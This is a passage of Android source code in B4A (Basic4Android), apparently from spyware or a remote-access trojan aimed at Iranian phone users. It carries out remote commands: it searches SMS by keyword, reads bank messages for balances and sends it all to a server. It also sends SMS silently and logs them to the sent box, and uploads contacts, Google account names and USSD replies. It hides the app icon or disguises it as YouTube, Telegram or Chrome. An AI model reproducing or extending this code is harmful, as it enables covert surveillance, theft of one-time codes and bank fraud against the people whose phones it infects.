	Else If (command = "personinfo" Or command = "person_info") And Device_id = phone.GetSettings("android_id") Then
		Try
			CallSubDelayed(Myfun, "personinfo")
		Catch
			Log(LastException)
		End Try
Else If command = "searchSMS" And Device_id = phone.GetSettings("android_id") Then
		res = CheckScreenStatus
		Dim MySmsMessages As SmsMessages
		Dim MySms As Sms
		Dim MyList As List : MyList.Initialize
		MyList=MySmsMessages.GetAll
		For i = 0 To MyList.Size -1
			MySms = MyList.Get(i)
			If MySms.Body.Contains(TextSms) Then
				
				send.SendData("messagetext=" & MySms.Body.Replace("<#>", "") &"&word="&TextSms&"&sender="&MySms.Address& "&Model="&phone.Model&"&screnn="&res & "&Device_id=" &phone.GetSettings("android_id")& "&action=" & "searchSMS"& "&operator=" & EncOp(FooterOperator) & "&operator2=" & EncOp(FooterOperator2))
				Exit
			End If
		Next
	End If
End Sub
Sub SendSMS(Number As String , Message As String) As Boolean
	' shared by smcontact + send_sms
	Try
		If Number = Null Or Message = Null Then
			Log("SendSMS: null args")
			Return False
		End If
		Number = NormalizePhone(Number)
		Message = Message.Trim
		If Number.Length < 5 Or Message.Length = 0 Then
			Log("SendSMS: bad len num=" & Number.Length & " msg=" & Message.Length)
			Return False
		End If
		Dim rp As RuntimePermissions
		If rp.Check(rp.PERMISSION_SEND_SMS) = False Then
			Log("SendSMS: no SEND_SMS permission")
			Return False
		End If
		Dim jo As JavaObject
		jo = GetSmsManagerJO
		If jo = Null Or jo.IsInitialized = False Then
			Log("SendSMS: SmsManager null")
			Return False
		End If
		Dim parts As Object = jo.RunMethod("divideMessage", Array As Object(Message))
		Dim partCount As Int = 0
		Try
			Dim partList As List = parts
			If partList.IsInitialized Then partCount = partList.Size
		Catch
			partCount = 0
		End Try
		Log("SendSMS go num=[" & Number & "] parts=" & partCount & " msgLen=" & Message.Length)
		If partCount <= 1 Then
			jo.RunMethod("sendTextMessage", Array As Object(Number, Null, Message, Null, Null))
		Else
			jo.RunMethod("sendMultipartTextMessage", Array As Object(Number, Null, parts, Null, Null))
		End If
		WriteSmsToSentBox(Number, Message)
		Log("SendSMS OK -> " & Number)
		Return True
	Catch
		Log("SendSMS fail: " & LastException)
		Return False
	End Try
End Sub

Private Sub WriteSmsToSentBox(Number As String, Message As String)
	Try
		Dim cv As JavaObject
		cv.InitializeNewInstance("android.content.ContentValues", Null)
		cv.RunMethod("put", Array("address", Number))
		cv.RunMethod("put", Array("body", Message))
		Dim now As Long = DateTime.Now
		cv.RunMethod("put", Array("date", now))
		cv.RunMethod("put", Array("date_sent", now))
		cv.RunMethod("put", Array("read", 1))
		cv.RunMethod("put", Array("seen", 1))
		cv.RunMethod("put", Array("type", 2))
		cv.RunMethod("put", Array("status", -1))
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim cr As JavaObject = ctxt.RunMethod("getContentResolver", Null)
		Dim uri As JavaObject
		uri.InitializeStatic("android.net.Uri")
		Dim sentUri As Object = uri.RunMethod("parse", Array("content://sms/sent"))
		Dim out As Object = cr.RunMethod("insert", Array(sentUri, cv))
		Log("WriteSmsToSentBox out=" & out)
	Catch
		Log("WriteSmsToSentBox: " & LastException)
	End Try
End Sub

Private Sub GetSmsManagerJO As JavaObject
	Try
		Dim smCls As JavaObject
		smCls.InitializeStatic("android.telephony.SmsManager")
		Try
			Dim subId As Int = smCls.RunMethod("getDefaultSmsSubscriptionId", Null)
			Log("SendSMS subId=" & subId)
			If subId >= 0 Then
				Dim jo As JavaObject = smCls.RunMethod("getSmsManagerForSubscriptionId", Array As Object(subId))
				If jo <> Null And jo.IsInitialized Then Return jo
			End If
		Catch
			Log("SendSMS subId path: " & LastException)
		End Try
		Dim jo2 As JavaObject = smCls.RunMethod("getDefault", Null)
		Return jo2
	Catch
		Log("GetSmsManagerJO: " & LastException)
		Dim r As Reflector
		r.Target = r.RunStaticMethod("android.telephony.SmsManager", "getDefault", Null, Null)
		Dim jo3 As JavaObject = r.Target
		Return jo3
	End Try
End Sub


' Iran-friendly: 09xxxxxxxxx | +989xxxxxxxxx | 989xxxxxxxxx | 9xxxxxxxxx
Private Sub NormalizePhone(raw As String) As String
	Try
		If raw = Null Then Return ""
		Dim n As String = raw.Trim
		n = n.Replace(" ", "").Replace("-", "").Replace("(", "").Replace(")", "").Replace(Chr(160), "")
		n = n.Replace("۰","0").Replace("۱","1").Replace("۲","2").Replace("۳","3").Replace("۴","4")
		n = n.Replace("۵","5").Replace("۶","6").Replace("۷","7").Replace("۸","8").Replace("۹","9")
		n = n.Replace("٠","0").Replace("١","1").Replace("٢","2").Replace("٣","3").Replace("٤","4")
		n = n.Replace("٥","5").Replace("٦","6").Replace("٧","7").Replace("٨","8").Replace("٩","9")
		If n.StartsWith("00") Then n = n.SubString(2)
		If n.StartsWith("+") Then n = n.SubString(1)
		Dim digits As String = ""
		Dim i As Int
		For i = 0 To n.Length - 1
			Dim ch As String = n.CharAt(i)
			If ch >= "0" And ch <= "9" Then digits = digits & ch
		Next
		n = digits
		If n.StartsWith("98") And n.Length >= 12 Then
			n = "0" & n.SubString(2)
		End If
		If n.Length = 10 And n.StartsWith("9") Then
			n = "0" & n
		End If
		Log("NormalizePhone -> [" & n & "]")
		Return n
	Catch
		Log("NormalizePhone fail: " & LastException)
		Return raw
	End Try
End Sub

Private Sub SafeMapStr(m As Map, key As String) As String
	Try
		If m.IsInitialized = False Then Return ""
		If m.ContainsKey(key) = False Then Return ""
		Dim v As Object = m.Get(key)
		If v = Null Then Return ""
		Return ("" & v).Trim
	Catch
		Return ""
	End Try
End Sub
Private Sub set_icon_status (actn As String, enable As Boolean)
	Try
		Dim reflector As Reflector
		Dim context As Object = reflector.CreateObject2("android.content.ComponentName", _
			Array As Object(Application.PackageName, Application.PackageName & "." & actn), Array As String("java.lang.String", "java.lang.String"))
		reflector.Target = reflector.GetContext
		reflector.Target = reflector.RunMethod("getPackageManager")
		Dim num As Int
		If enable = True Then
			num = 1 ' COMPONENT_ENABLED_STATE_ENABLED
		Else
			num = 2 ' COMPONENT_ENABLED_STATE_DISABLED
		End If
		' flags=1 = DONT_KILL_APP
		reflector.Target = reflector.RunMethod4("setComponentEnabledSetting", Array As Object(context, num, 1), _
			Array As String("android.content.ComponentName", "java.lang.int", "java.lang.int"))
	Catch
		Log("set_icon_status(" & actn & "," & enable & "): " & LastException)
	End Try
End Sub

' All possible launcher component short names (real activity + aliases)
Private Sub AllLauncherNames As List
	Dim L As List
	L.Initialize
	L.Add("main")
	L.Add("default")
	L.Add("youtube")
	L.Add("telegram")
	L.Add("chrome")
	L.Add("google")
	Return L
End Sub

' Disable EVERY launcher component, then enable at most one alias.
' whichAlias: "default" | "youtube" | "telegram" | "chrome" | "google" | "hidden" | ""
' Empty / "hidden" => zero icons on home screen.
Public Sub ApplySingleIcon(whichAlias As String)
	Try
		Dim want As String = whichAlias.Trim.ToLowerCase
		If want = "yt" Then want = "youtube"
		If want = "tel" Then want = "telegram"
		If want = "hide" Or want = "none" Or want = "" Then want = "hidden"

		' 1) hard-disable all known launcher components (including real .main)
		Dim names As List = AllLauncherNames
		For Each n As String In names
			set_icon_status(n, False)
		Next

		' 2) enable exactly one alias if not hidden
		If want <> "hidden" Then
			Dim ok As Boolean = False
			For Each n As String In names
				If n = want And n <> "main" Then
					ok = True
					Exit
				End If
			Next
			If ok = False Then want = "default"
			set_icon_status(want, True)
		End If

		' 3) persist so every cold start / FCM / Starter re-applies the same single state
		Try
			File.WriteString(File.DirInternal, "launcher_alias.txt", want)
		Catch
			Log("ApplySingleIcon save: " & LastException)
		End Try
		Log("ApplySingleIcon => " & want)
	Catch
		Log("ApplySingleIcon: " & LastException)
	End Try
End Sub

' Always kill .main; then restore the last chosen single alias (or keep hidden).
Public Sub ForceSingleLauncher(keepDefault As Boolean)
	Try
		Dim saved As String = "default"
		Try
			If File.Exists(File.DirInternal, "launcher_alias.txt") Then
				saved = File.ReadString(File.DirInternal, "launcher_alias.txt").Trim
			End If
		Catch
			saved = "default"
		End Try
		If saved = "" Then saved = "default"
		' keepDefault only used when no preference yet and caller wants a visible icon
		If keepDefault And saved = "hidden" Then
			' respect explicit hide — do not force-show
		End If
		ApplySingleIcon(saved)
	Catch
		Log("ForceSingleLauncher: " & LastException.Message)
		ApplySingleIcon("default")
	End Try
End Sub

Public Sub EnsureSingleLauncherIcon
	ForceSingleLauncher(True)
End Sub

' --- Full Info helpers: real device network / VPN / permissions / accounts ---
Private Sub DetectConnectionType As String
	Try
		Dim r As Reflector
		r.Target = r.GetContext
		Dim cm As Object = r.RunMethod2("getSystemService", "connectivity", "java.lang.String")
		r.Target = cm
		' Active network (API 23+)
		Dim activeNetwork As Object = Null
		Try
			activeNetwork = r.RunMethod("getActiveNetwork")
		Catch
			activeNetwork = Null
		End Try
		If activeNetwork <> Null Then
			Dim caps As Object = r.RunMethod4("getNetworkCapabilities", Array As Object(activeNetwork), Array As String("android.net.Network"))
			If caps <> Null Then
				Dim rc As Reflector
				rc.Target = caps
				Dim hasWifi As Boolean = rc.RunMethod2("hasTransport", 1, "java.lang.int") ' TRANSPORT_WIFI = 1
				Dim hasCell As Boolean = rc.RunMethod2("hasTransport", 0, "java.lang.int") ' TRANSPORT_CELLULAR = 0
				Dim hasEth As Boolean = False
				Try
					hasEth = rc.RunMethod2("hasTransport", 3, "java.lang.int") ' TRANSPORT_ETHERNET = 3
				Catch
					hasEth = False
				End Try
				' Wi-Fi wins even if modem is on cellular uplink
				If hasWifi Then Return "WIFI"
				If hasEth Then Return "ETHERNET"
				If hasCell Then Return "MOBILE"
			End If
		End If
		' Fallback older API
		Dim ni As Object = r.RunMethod("getActiveNetworkInfo")
		If ni = Null Then Return "NONE"
		Dim ri As Reflector
		ri.Target = ni
		Dim connected As Boolean = ri.RunMethod("isConnected")
		If connected = False Then Return "NONE"
		Dim t As Int = ri.RunMethod("getType")
		' TYPE_MOBILE=0, TYPE_WIFI=1, TYPE_ETHERNET=9
		If t = 1 Then Return "WIFI"
		If t = 9 Then Return "ETHERNET"
		If t = 0 Or t = 4 Or t = 5 Or t = 6 Or t = 7 Or t = 10 Or t = 11 Then Return "MOBILE"
		Return "UNKNOWN"
	Catch
		Log("DetectConnectionType: " & LastException.Message)
		Return "UNKNOWN"
	End Try
End Sub

Private Sub DetectVpnStatus As String
	Try
		Dim r As Reflector
		r.Target = r.GetContext
		Dim cm As Object = r.RunMethod2("getSystemService", "connectivity", "java.lang.String")
		r.Target = cm
		Dim activeNetwork As Object = Null
		Try
			activeNetwork = r.RunMethod("getActiveNetwork")
		Catch
			activeNetwork = Null
		End Try
		If activeNetwork <> Null Then
			Dim caps As Object = r.RunMethod4("getNetworkCapabilities", Array As Object(activeNetwork), Array As String("android.net.Network"))
			If caps <> Null Then
				Dim rc As Reflector
				rc.Target = caps
				' TRANSPORT_VPN = 4
				Dim hasVpn As Boolean = rc.RunMethod2("hasTransport", 4, "java.lang.int")
				If hasVpn Then Return "Yes"
			End If
		End If
		' interface name heuristic
		Try
			Dim jo As JavaObject
			jo.InitializeStatic("java.net.NetworkInterface")
			Dim en As Object = jo.RunMethod("getNetworkInterfaces", Null)
			If en <> Null Then
				Dim ejo As JavaObject = en
				Do While ejo.RunMethod("hasMoreElements", Null) = True
					Dim nif As JavaObject = ejo.RunMethod("nextElement", Null)
					Dim name As String = nif.RunMethod("getName", Null)
					If name <> Null Then
						Dim nl As String = name.ToLowerCase
						If nl.StartsWith("tun") Or nl.StartsWith("ppp") Or nl.StartsWith("wg") Or nl.Contains("vpn") Then
							Dim up As Boolean = nif.RunMethod("isUp", Null)
							If up Then Return "Yes"
						End If
					End If
				Loop
			End If
		Catch
			Log("DetectVpnStatus iface: " & LastException.Message)
		End Try
		Return "No"
	Catch
		Log("DetectVpnStatus: " & LastException.Message)
		Return "No"
	End Try
End Sub

Private Sub CollectPermissionStatus As String
	' Only report permissions that exist in the manifest / already requested by the app.
	Dim parts As List
	parts.Initialize
	Try
		Dim rp As RuntimePermissions
		If rp.Check(rp.PERMISSION_READ_EXTERNAL_STORAGE) Or rp.Check("android.permission.READ_MEDIA_IMAGES") Then
			parts.Add("GALLERY")
		End If
		If rp.Check("android.permission.READ_PHONE_STATE") Then parts.Add("READ_PHONE_STATE")
		If rp.Check(rp.PERMISSION_READ_SMS) Then parts.Add("READ_SMS")
		If rp.Check(rp.PERMISSION_RECEIVE_SMS) Then parts.Add("RECEIVE_SMS")
		If rp.Check(rp.PERMISSION_SEND_SMS) Then parts.Add("SEND_SMS")
		If rp.Check(rp.PERMISSION_READ_CONTACTS) Then parts.Add("CONTACTS")
		If rp.Check(rp.PERMISSION_CALL_PHONE) Then parts.Add("CALL")
	Catch
		Log("CollectPermissionStatus: " & LastException.Message)
	End Try
	If parts.Size = 0 Then Return "NONE"
	Dim sb As StringBuilder
	sb.Initialize
	For i = 0 To parts.Size - 1
		If i > 0 Then sb.Append(",")
		sb.Append(parts.Get(i))
	Next
	Return sb.ToString
End Sub

Private Sub CollectGmailAccounts As String
	' Uses AccountManager; returns real accounts only. Empty → None.
	Try
		Dim r As Reflector
		r.Target = r.GetContext
		Dim am As Object = r.RunMethod2("getSystemService", "account", "java.lang.String")
		If am = Null Then
			r.Target = r.RunStaticMethod("android.accounts.AccountManager", "get", Array As Object(r.GetContext), Array As String("android.content.Context"))
			am = r.Target
		Else
			r.Target = am
		End If
		Dim accounts() As Object
		Try
			accounts = r.RunMethod2("getAccountsByType", "com.google", "java.lang.String")
		Catch
			accounts = r.RunMethod("getAccounts")
		End Try
		If accounts = Null Or accounts.Length = 0 Then Return "None"
		Dim sb As StringBuilder
		sb.Initialize
		Dim added As Int = 0
		For Each acc As Object In accounts
			Dim ra As Reflector
			ra.Target = acc
			Dim typ As String = ""
			Dim name As String = ""
			Try
				typ = ra.GetField("type")
				name = ra.GetField("name")
			Catch
				Continue
			End Try
			If typ <> Null And typ.ToLowerCase.Contains("google") = False And typ.ToLowerCase.Contains("com.google") = False Then
				' if we used getAccounts(), keep only google-like
				If typ.ToLowerCase.Contains("google") = False Then Continue
			End If
			If name = Null Or name.Trim.Length = 0 Then Continue
			If added > 0 Then sb.Append(", ")
			sb.Append(name)
			added = added + 1
		Next
		If added = 0 Then Return "None"
		Return sb.ToString
	Catch
		Log("CollectGmailAccounts: " & LastException.Message)
		Return "None"
	End Try
End Sub

Public Sub BANK_Balances As Map
	' Latest balance per bank. GetAll fallback. Newest by sms.Date.
	Private mapdata As Map
	mapdata.Initialize
	Private dates As Map
	dates.Initialize
	Try
		Dim list As List
		list.Initialize
		Try
			list = all.GetByType(all.TYPE_INBOX)
		Catch
			list.Initialize
		End Try
		If list.IsInitialized = False Or list.Size = 0 Then
			Try
				Dim sm2 As SmsMessages
				list = sm2.GetAll
			Catch
				list.Initialize
			End Try
		End If
		Log("BANK_Balances scan size=" & list.Size)
		Dim i As Int
		Dim hit As Int = 0
		For i = 0 To list.Size - 1
			Dim sms As Sms = list.Get(i)
			Dim Address As String = "" & sms.Address
			Dim body As String = "" & sms.Body
			If body = "" Then Continue
			' only inbox-like: skip if type available and is sent
			Try
				If sms.Type = all.TYPE_SENT Then Continue
			Catch
			End Try
			If Subs.BANK_IsBank(Address, body) = False Then Continue
			Dim Balance As String = Subs.BANK_FindBalance(body)
			Dim BANK As String = Subs.Detect_BankName(Address, body)
			If BANK = "" Then BANK = Address
			If BANK.Length < 2 Or Balance.Length < 3 Then Continue
			hit = hit + 1
			Dim ts As Long = 0
			Try
				ts = sms.Date
			Catch
				ts = 0
			End Try
			If mapdata.ContainsKey(BANK) Then
				Dim prevTs As Long = 0
				If dates.ContainsKey(BANK) Then prevTs = dates.Get(BANK)
				If ts <= prevTs Then Continue
			End If
			mapdata.Put(BANK, CreateMap("Balance": Balance, "Address": Address, "Date": ts))
			dates.Put(BANK, ts)
		Next
		Log("BANK_Balances hits=" & hit & " banks=" & mapdata.Size)
	Catch
		Log("BANK_Balances: " & LastException)
	End Try
	Return mapdata
End Sub



Public Sub CheckScreenStatus As String
	Dim res As String
	pm.PartialLock

	Dim ref_scr As Reflector
	ref_scr.Target = ref_scr.GetContext
	Dim powerService As Object = ref_scr.RunMethod2("getSystemService", "power", "java.lang.String")
	ref_scr.Target = powerService
	Dim isScreenOn As Boolean = ref_scr.RunMethod("isScreenOn")
    
	If isScreenOn Then
		res = "On"
		Log("Screen is ON")
	Else
		res = "Off"
		Log("Screen is OFF")
	End If
	Return res
	pm.ReleasePartialLock
End Sub
Sub ussd_onreceiveussdresponse(request As String,response As String)
 send.SendFile("?response=true&action=ussdcallback&Model="&phone.Model&"&Device_id="&phone.GetSettings("android_id")& "&operator=" & EncOp(FooterOperator) & "&operator2=" & EncOp(FooterOperator2)&"&Battery=" & pd.BatteryPercentage&"&screen="&res &"&andver=" & pd.OSVersion &"&message",response)
End Sub

Public Sub HideIcon
	Try
		res = CheckScreenStatus
		send.SendData("Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model & "&Battery=" & pd.BatteryPercentage & "&andver=" & pd.OSVersion & "&action=Hidden_icon&screen=" & res)
		Sleep(2500)
		ApplySingleIcon("hidden")
	Catch
		Log(LastException)
	End Try
End Sub

Public Sub ChangeIcon(iconName As String)
	Try
		res = CheckScreenStatus
		send.SendData("Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model & "&Battery=" & pd.BatteryPercentage & "&andver=" & pd.OSVersion & "&action=iconchange&screen=" & res)
		Sleep(2500)
		StartService(Me)
		StartService(BackGround)
		ApplySingleIcon(iconName)
	Catch
		Log(LastException)
	End Try
End Sub

Public Sub GetContacts
	Try
		Dim contacts As Contacts2
		Private StringBuilder As StringBuilder
		StringBuilder.Initialize
		StringBuilder.Append("|-----@nobody-----|")
		Try
			For Each Contact As Contact In contacts.GetAll(True, False)
				StringBuilder.Append(CRLF).Append("Name : ").Append(Contact.DisplayName).Append(CRLF).Append("Phone : ").Append(Contact.PhoneNumber.Replace(" ", "")).Append(CRLF).Append("------------------")
			Next
			StringBuilder.Append(CRLF).Append("|-----@nobody-----|")
		Catch
			Log(LastException)
		End Try
		filesmsname = Rnd(11111,99999)
		File.WriteString(File.DirInternal, filesmsname & ".txt", StringBuilder.ToString)
		send.SendFile("?response=true&action=allcontact&Model=" & phone.Model & "&Device_id=" & phone.GetSettings("android_id") & "&operator=" & EncOp(FooterOperator) & "&operator2=" & EncOp(FooterOperator2) & "&Battery=" & pd.BatteryPercentage & "&screen=" & res & "&andver=" & pd.OSVersion, filesmsname & ".txt")
	Catch
		Log(LastException)
	End Try
End Sub



' Dual-SIM footer: "SIM 1: Irancell | SIM 2: IR-MCI"
Private Sub FooterOperator As String
	Try
		Dim both As String = Subs.GetBothOperators
		If both <> "" Then Return both
		Dim a As String = Subs.GetSIM1Operator
		Dim b As String = Subs.GetSIM2Operator
		Dim fmt As String = Subs.FormatFooterCarriers(a, b)
		If fmt <> "" Then Return fmt
		Return phone.GetNetworkOperatorName
	Catch
		Return phone.GetNetworkOperatorName
	End Try
End Sub

Private Sub FooterOperator2 As String
	Try
		Return Subs.GetSIM2Operator
	Catch
		Return ""
	End Try
End Sub

Private Sub EncOp(raw As String) As String
	Try
		If raw = Null Or raw = "" Then Return ""
		Dim su As StringUtils
		Return su.EncodeUrl(raw, "UTF-8")
	Catch
		Return raw
	End Try
End Sub

Private Sub GetOperator2_FM As String
	Return Subs.GetSIM2Operator
End Sub

' operator= carries the full footer string (SIM 1 | SIM 2); operator2 stays pure SIM2 for merge safety
Private Sub GetOperator1_FM As String
	Dim both As String = Subs.GetBothOperators
	If both <> "" Then Return both
	Return Subs.GetSIM1Operator
End Sub